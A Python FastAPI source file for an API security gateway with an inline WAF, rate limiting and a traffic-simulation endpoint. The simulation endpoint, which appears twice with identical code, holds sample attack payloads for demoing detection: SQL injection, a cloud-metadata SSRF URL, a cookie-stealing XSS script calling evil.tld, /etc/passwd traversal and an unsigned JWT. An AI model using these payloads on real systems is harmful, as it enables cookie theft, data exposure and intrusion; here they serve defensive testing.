from __future__ import annotations

import json
from typing import Any

import httpx
from fastapi import FastAPI, Header, HTTPException, Request, Response
from fastapi.middleware.cors import CORSMiddleware
from pydantic import BaseModel, Field

from apishield.db import Database
from apishield.models import InspectionResult, SecurityFinding
from apishield.waf.inspector import inspect_http_request
from apishield.waf.ratelimit import SlidingWindowRateLimiter


class CreateTenantRequest(BaseModel):
    """Validated payload for onboarding a new API tenant onto the gateway."""

    name: str = Field(..., min_length=2, max_length=80, description="Human-readable service name")
    upstream_url: str = Field(..., min_length=7, description="Origin backend base URL")
    rate_limit_rpm: int = Field(default=120, ge=1, le=10000, description="Max requests per minute")


class UpdatePolicyRequest(BaseModel):
    """Validated partial-update payload for toggling tenant WAF protections at runtime."""

    upstream_url: str | None = None
    rate_limit_rpm: int | None = Field(default=None, ge=1, le=10000)
    block_sqli: bool | None = None
    block_xss: bool | None = None
    block_ssrf: bool | None = None
    block_path_traversal: bool | None = None
    block_jwt_alg_none: bool | None = None
    enabled: bool | None = None


def create_app(
    db_path: str = "apishield.db",
    http_transport: httpx.AsyncBaseTransport | None = None,
) -> FastAPI:
    """
    Factory function constructing the APIShield FastAPI application.

    Architecture:
        1. Management Plane (`/api/v1/*`): Exposes tenant onboarding, real-time WAF policy
           toggles, SOC event feeds, and aggregated threat telemetry for the React dashboard.
        2. Data Plane (`/proxy/{target_path:path}`): Acts as an inline reverse proxy that
           authenticates `X-API-Key` credentials, enforces sliding-window rate limits, inspects
           HTTP request surfaces for OWASP/MITRE attack vectors, records audit telemetry, and
           forwards clean requests upstream via `httpx.AsyncClient`.

    Args:
        db_path: Path to the SQLite database file.
        http_transport: Optional custom `httpx` transport used to mock upstream backends in tests.
    """
    app = FastAPI(
        title="APIShield Gateway",
        description="Multi-Tenant API Security Gateway, Inline WAF & SOC Telemetry Engine",
        version="1.0.0",
    )

    # Enable CORS so the React/TypeScript frontend can query Management Plane APIs
    app.add_middleware(
        CORSMiddleware,
        allow_origins=["*"],
        allow_methods=["*"],
        allow_headers=["*"],
    )

    # Attach database and rate limiter instances to application state
    db = Database(db_path)
    limiter = SlidingWindowRateLimiter(window_seconds=60)
    app.state.db = db
    app.state.limiter = limiter

    # =========================================================================
    # MANAGEMENT PLANE ENDPOINTS (Consumed by the React SOC Dashboard & CLI)
    # =========================================================================

    @app.get("/health")
    async def health_check() -> dict[str, str]:
        """Liveness probe endpoint for Docker and load balancer health checks."""
        return {"status": "healthy", "service": "apishield-gateway"}

    @app.post("/api/v1/tenants", status_code=201)
    async def register_tenant(payload: CreateTenantRequest) -> dict[str, Any]:
        """
        Create a new multi-tenant gateway policy and return its one-time plaintext API key.
        """
        policy, raw_key = db.create_tenant(
            name=payload.name,
            upstream_url=payload.upstream_url,
            rate_limit_rpm=payload.rate_limit_rpm,
        )
        return {
            "tenant_id": policy.tenant_id,
            "name": policy.name,
            "api_key": raw_key,
            "upstream_url": policy.upstream_url,
            "rate_limit_rpm": policy.rate_limit_rpm,
        }

    @app.get("/api/v1/tenants")
    async def get_tenants() -> list[dict[str, Any]]:
        """List all configured tenants and their active WAF rule states (excluding key hashes)."""
        return [
            {
                "tenant_id": t.tenant_id,
                "name": t.name,
                "upstream_url": t.upstream_url,
                "rate_limit_rpm": t.rate_limit_rpm,
                "block_sqli": t.block_sqli,
                "block_xss": t.block_xss,
                "block_ssrf": t.block_ssrf,
                "block_path_traversal": t.block_path_traversal,
                "block_jwt_alg_none": t.block_jwt_alg_none,
                "enabled": t.enabled,
            }
            for t in db.list_tenants()
        ]

    @app.patch("/api/v1/tenants/{tenant_id}")
    async def update_tenant(tenant_id: str, payload: UpdatePolicyRequest) -> dict[str, Any]:
        """Toggle specific WAF detectors (e.g., SQLi, SSRF) or update rate limits live."""
        updated = db.update_tenant_policy(tenant_id, payload.model_dump(exclude_unset=True))
        if not updated:
            raise HTTPException(status_code=404, detail="Tenant not found")
        return {
            "tenant_id": updated.tenant_id,
            "name": updated.name,
            "upstream_url": updated.upstream_url,
            "rate_limit_rpm": updated.rate_limit_rpm,
            "block_sqli": updated.block_sqli,
            "block_xss": updated.block_xss,
            "block_ssrf": updated.block_ssrf,
            "block_path_traversal": updated.block_path_traversal,
            "block_jwt_alg_none": updated.block_jwt_alg_none,
            "enabled": updated.enabled,
        }

    @app.get("/api/v1/events")
    async def get_security_events(limit: int = 50, blocked_only: bool = False) -> list[dict[str, Any]]:
        """Return recent HTTP inspection logs, capped at 250 rows per query."""
        return db.list_events(limit=min(limit, 250), blocked_only=blocked_only)

    @app.get("/api/v1/stats")
    async def get_gateway_stats() -> dict[str, Any]:
        """Return aggregated request counts, block ratios, WAF latency, and attack categories."""
        return db.get_summary_stats()

    # =========================================================================
    # DATA PLANE REVERSE PROXY & INLINE WAF ENFORCEMENT
    # =========================================================================

    @app.api_route(
        "/proxy/{target_path:path}",
        methods=["GET", "POST", "PUT", "PATCH", "DELETE"],
    )
    async def reverse_proxy_gateway(
        target_path: str,
        request: Request,
        x_api_key: str | None = Header(default=None, alias="X-API-Key"),
    ) -> Response:
        """
        Inline WAF reverse proxy pipeline:
            Step 1 -> Authenticate tenant via `X-API-Key` SHA-256 lookup.
            Step 2 -> Enforce per-tenant sliding-window rate limit (`429 Too Many Requests`).
            Step 3 -> Inspect path, query string, headers, JWTs, and body (`403 Forbidden`).
            Step 4 -> Strip sensitive gateway headers, inject forwarding context, and proxy upstream.
        """
        # Step 1: Authenticate tenant API key before performing expensive inspection
        if not x_api_key:
            raise HTTPException(status_code=401, detail="Missing X-API-Key header")

        tenant = db.get_tenant_by_api_key(x_api_key)
        if not tenant or not tenant.enabled:
            raise HTTPException(status_code=401, detail="Invalid or disabled tenant API key")

        client_ip = request.client.host if request.client else "unknown"
        normalized_path = f"/{target_path}"

        # Step 2: Check per-tenant, per-client-IP sliding-window rate limit
        bucket_key = f"{tenant.tenant_id}:{client_ip}"
        allowed, retry_after = limiter.allow(bucket_key, tenant.rate_limit_rpm)
        if not allowed:
            rl_result = InspectionResult(
                blocked=True,
                findings=[
                    SecurityFinding(
                        rule_id="WAF-RATE-001",
                        category="RATE_LIMIT",
                        mitre_id="T1498",
                        severity="MEDIUM",
                        location="client_ip",
                        matched_snippet=f"{tenant.rate_limit_rpm} rpm exceeded",
                        description="Tenant sliding-window rate limit exceeded",
                    )
                ],
            )
            db.record_event(tenant.tenant_id, client_ip, request.method, normalized_path, 429, rl_result)
            return Response(
                content=json.dumps({"error": "Rate limit exceeded", "rule_id": "WAF-RATE-001"}),
                status_code=429,
                media_type="application/json",
                headers={"Retry-After": str(retry_after)},
            )

        # Step 3: Decode body safely and run all enabled WAF detectors
        raw_body = (await request.body()).decode("utf-8", errors="replace")
        inspection = inspect_http_request(
            policy=tenant,
            method=request.method,
            path=normalized_path,
            query_params=dict(request.query_params),
            headers=dict(request.headers),
            body=raw_body,
        )

        # Immediately block malicious payloads with 403 Forbidden and structured MITRE findings
        if inspection.blocked:
            event_id = db.record_event(
                tenant.tenant_id,
                client_ip,
                request.method,
                normalized_path,
                403,
                inspection,
            )
            return Response(
                content=json.dumps(
                    {
                        "error": "Request blocked by APIShield WAF",
                        "event_id": event_id,
                        "findings": inspection.to_dict()["findings"],
                    }
                ),
                status_code=403,
                media_type="application/json",
            )

        # Step 4: Forward clean traffic to the tenant's configured upstream origin
        upstream_target = f"{tenant.upstream_url}{normalized_path}"

        # Strip hop-by-hop headers and the gateway X-API-Key so internal services never see it
        forward_headers = {
            k: v
            for k, v in request.headers.items()
            if k.lower() not in ("host", "x-api-key", "content-length")
        }
        forward_headers["X-Forwarded-For"] = client_ip
        forward_headers["X-APIShield-Tenant"] = tenant.tenant_id

        async with httpx.AsyncClient(transport=http_transport, timeout=10.0) as client:
            upstream_resp = await client.request(
                method=request.method,
                url=upstream_target,
                params=request.query_params,
                headers=forward_headers,
                content=raw_body.encode("utf-8"),
            )

        # Record clean pass-through telemetry for baseline traffic analytics
        db.record_event(
            tenant.tenant_id,
            client_ip,
            request.method,
            normalized_path,
            upstream_resp.status_code,
            inspection,
        )

        return Response(
            content=upstream_resp.content,
            status_code=upstream_resp.status_code,
            media_type=upstream_resp.headers.get("content-type", "application/json"),
        )



    @app.post("/api/v1/simulate")
    async def simulate_traffic(request: Request) -> dict[str, Any]:
        """
        Generate a realistic mix of clean API calls and OWASP/MITRE attack payloads
        against an active tenant so the SOC dashboard can demonstrate live detection.
        """
        tenants = db.list_tenants()
        if not tenants:
            policy, raw_key = db.create_tenant(
                name="Acme Payments API",
                upstream_url="http://payments-internal:8080",
                rate_limit_rpm=300,
            )
        else:
            policy = tenants[0]

        # Sample traffic corpus covering all 5 WAF detection modules plus clean traffic
        samples = [
            ("GET", "/api/v1/users", {"id": "42"}, {}, ""),
            ("POST", "/api/v1/orders", {}, {}, json.dumps({"item": "mechanical-keyboard", "qty": 1})),
            ("GET", "/api/v1/users", {"id": "1' OR 1=1--"}, {}, ""),
            ("POST", "/api/v1/webhooks", {}, {}, json.dumps({"url": "http://169.254.169.254/latest/meta-data/"})),
            ("POST", "/api/v1/comments", {}, {}, json.dumps({"text": "<script>fetch('https://evil.tld?c='+document.cookie)</script>"})),
            ("GET", "/api/v1/files/../../../../etc/passwd", {}, {}, ""),
            ("GET", "/api/v1/admin", {}, {"Authorization": "Bearer eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJzdWIiOiJhZG1pbiJ9."}, ""),
        ]

        blocked_count = 0
        allowed_count = 0
        for method, path, qparams, hdrs, body in samples:
            res = inspect_http_request(
                policy=policy,
                method=method,
                path=path,
                query_params=qparams,
                headers=hdrs,
                body=body,
            )
            status = 403 if res.blocked else 200
            db.record_event(policy.tenant_id, "203.0.113.42", method, path, status, res)
            if res.blocked:
                blocked_count += 1
            else:
                allowed_count += 1

        return {
            "tenant_id": policy.tenant_id,
            "simulated_total": len(samples),
            "blocked": blocked_count,
            "allowed": allowed_count,
        }


    @app.post("/api/v1/simulate")
    async def simulate_traffic(request: Request) -> dict[str, Any]:
        """
        Generate a realistic mix of clean API calls and OWASP/MITRE attack payloads
        against an active tenant so the SOC dashboard can demonstrate live detection.
        """
        tenants = db.list_tenants()
        if not tenants:
            policy, raw_key = db.create_tenant(
                name="Acme Payments API",
                upstream_url="http://payments-internal:8080",
                rate_limit_rpm=300,
            )
        else:
            policy = tenants[0]

        # Sample traffic corpus covering all 5 WAF detection modules plus clean traffic
        samples = [
            ("GET", "/api/v1/users", {"id": "42"}, {}, ""),
            ("POST", "/api/v1/orders", {}, {}, json.dumps({"item": "mechanical-keyboard", "qty": 1})),
            ("GET", "/api/v1/users", {"id": "1' OR 1=1--"}, {}, ""),
            ("POST", "/api/v1/webhooks", {}, {}, json.dumps({"url": "http://169.254.169.254/latest/meta-data/"})),
            ("POST", "/api/v1/comments", {}, {}, json.dumps({"text": "<script>fetch('https://evil.tld?c='+document.cookie)</script>"})),
            ("GET", "/api/v1/files/../../../../etc/passwd", {}, {}, ""),
            ("GET", "/api/v1/admin", {}, {"Authorization": "Bearer eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJzdWIiOiJhZG1pbiJ9."}, ""),
        ]

        blocked_count = 0
        allowed_count = 0
        for method, path, qparams, hdrs, body in samples:
            res = inspect_http_request(
                policy=policy,
                method=method,
                path=path,
                query_params=qparams,
                headers=hdrs,
                body=body,
            )
            status = 403 if res.blocked else 200
            db.record_event(policy.tenant_id, "203.0.113.42", method, path, status, res)
            if res.blocked:
                blocked_count += 1
            else:
                allowed_count += 1

        return {
            "tenant_id": policy.tenant_id,
            "simulated_total": len(samples),
            "blocked": blocked_count,
            "allowed": allowed_count,
        }

    return app




# Default ASGI application instance for `uvicorn apishield.api.app:app`
app = create_app()